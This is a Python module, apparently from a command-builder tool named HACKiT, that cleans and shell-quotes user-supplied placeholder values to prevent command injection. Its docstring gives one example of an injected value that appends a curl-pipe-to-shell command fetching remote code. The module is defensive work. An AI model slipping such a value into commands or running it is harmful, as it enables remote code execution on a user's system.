"""
Input handling shared by the terminal and GUI command builders.

HACKiT never executes anything. Its command builders produce a string
that the USER copies into their own shell, so a filled-in placeholder
value is effectively typed into a shell by a person who trusts what
HACKiT showed them. That makes shell metacharacters the real risk: a
"target" of `10.0.0.1; curl http://x | sh` would otherwise become a
second command when pasted.

So values are (1) stripped of control characters (a newline could start
a second command), and (2) shell-quoted with shlex.quote whenever they
contain anything beyond plain path/host characters, so the user's shell
sees one literal argument. A warning explains when quoting was needed.
(A value that starts with '-' is flagged separately: quoting does not
stop a tool from reading it as an option.)
"""
from __future__ import annotations

import re
import shlex

PLACEHOLDER_RE = re.compile(r"<([a-zA-Z0-9_\- ]+)>")
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_SHELL_SPECIAL = re.compile(r"""[;&|`$()<>\\!{}*?\[\]#"'\s]""")


def clean_value(value: str) -> str:
    """Strips control characters (including newlines) and surrounding whitespace."""
    return _CONTROL.sub("", value).strip()


def flag_injection_warning(placeholder: str, value: str) -> str | None:
    """
    Returns a short warning if `value` looks like it would be read as a
    command-line flag rather than a literal argument (e.g. a target
    that starts with '-'), or None if it looks fine.
    """
    v = value.strip()
    if not v:
        return None
    if v.startswith("-"):
        return (
            f"'{value}' starts with '-' — it will be parsed as an extra flag, "
            f"not a literal value for {placeholder!r}. Double-check this is what you intended."
        )
    return None


def shell_warning(placeholder: str, value: str) -> str | None:
    """Warns when a value contains characters a shell treats specially (HACKiT quotes them)."""
    v = clean_value(value)
    if v and _SHELL_SPECIAL.search(v):
        return (
            f"{placeholder!r} contains characters your shell treats specially (such as ; & | $ ` quotes or spaces). "
            "HACKiT quotes it so it is passed as one literal value. Check the command still does what you intend."
        )
    return None


def _quote(value: str) -> str:
    if value == "~" or value.startswith("~/"):
        # keep tilde expansion working for paths like ~/words.txt, but quote the rest
        return "~" + (("/" + shlex.quote(value[2:])) if len(value) > 2 else "")
    return shlex.quote(value)


def render_command(template: str, values: dict[str, str], *, keep_missing: bool = False) -> str:
    """
    Fills <placeholders> in `template` with shell-safe values. Missing or empty values
    become the placeholder itself (keep_missing=True, for live previews) or nothing.
    """

    def repl(m: re.Match[str]) -> str:
        name = m.group(1)
        v = clean_value(values.get(name, ""))
        if not v:
            return f"<{name}>" if keep_missing else ""
        return _quote(v)

    return PLACEHOLDER_RE.sub(repl, template)
